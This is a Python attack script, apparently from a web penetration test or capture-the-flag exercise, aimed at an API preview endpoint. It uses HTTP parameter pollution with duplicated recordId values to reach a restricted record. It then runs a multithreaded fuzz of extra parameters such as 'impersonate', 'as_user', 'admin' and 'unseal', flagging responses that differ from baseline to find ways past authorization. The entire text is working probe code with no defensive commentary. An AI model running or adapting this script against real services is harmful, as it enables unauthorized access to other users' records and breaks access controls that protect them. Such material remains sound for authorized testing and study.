import requests, sys, json, concurrent.futures as cf, re
from lib import B, login
s=requests.Session(); login(s)
s.mount('http://', requests.adapters.HTTPAdapter(pool_maxsize=16))
P='/api/partners/atlas/preview'
rec=s.get(B+P+'?recordId=rec-104&recordId=rec-eclipse-772').json()['receipt']
words=list(dict.fromkeys(w.strip() for w in open('params.txt',encoding='latin1') if w.strip()))
extra=['receipt','previewReceipt','preview_receipt','receiptToken','receipt_token','renderer','render','mode','format','view','content','include','expand','fields','full','raw','download','export','output','type','as','reference','ref','batch','transfer','transferId','documentId','document','doc','docId','workflow','workflowId','approval','approvalId','handoffId','handoff','token','ticket','grant','sig','signature','aud','audience','sub','subject','user','as_user','impersonate','partner','partnerId','record','record_id','recordID','RecordId','recordIds','policy','match','matching','sealed','unseal','retention','appendix','debug','admin','internal','legacy','version','v','api_version']
words=list(dict.fromkeys(extra+words))
def norm(t):
    try: j=json.loads(t); j.pop('receipt',None); return json.dumps(j,sort_keys=True)
    except Exception: return t
bases={
 'single': (P, {'recordId':'rec-eclipse-772'}),
 'hpp':    (P, [('recordId','rec-104'),('recordId','rec-eclipse-772')]),
 'r104':   (P, {'recordId':'rec-104'}),
}
ref={}
for k,(p,q) in bases.items():
    r=s.get(B+p,params=q); ref[k]=(r.status_code,norm(r.text)); print('BASE',k,ref[k],flush=True)
def f(a):
    k,w,val=a
    p,q=bases[k]
    qq=list(q.items()) if isinstance(q,dict) else list(q)
    qq.append((w,val))
    for _ in range(3):
        try:
            r=s.get(B+p,params=qq,timeout=20); break
        except Exception: r=None
    if r is None: return ('ERR',k,w)
    if (r.status_code,norm(r.text))!=ref[k]: return (k,w,r.status_code,r.text[:400])
jobs=[(k,w,rec) for w in words for k in ('single','hpp','r104')]
with cf.ThreadPoolExecutor(12) as ex:
    for x in ex.map(f,jobs):
        if x: print(x,flush=True)
print('done',flush=True)
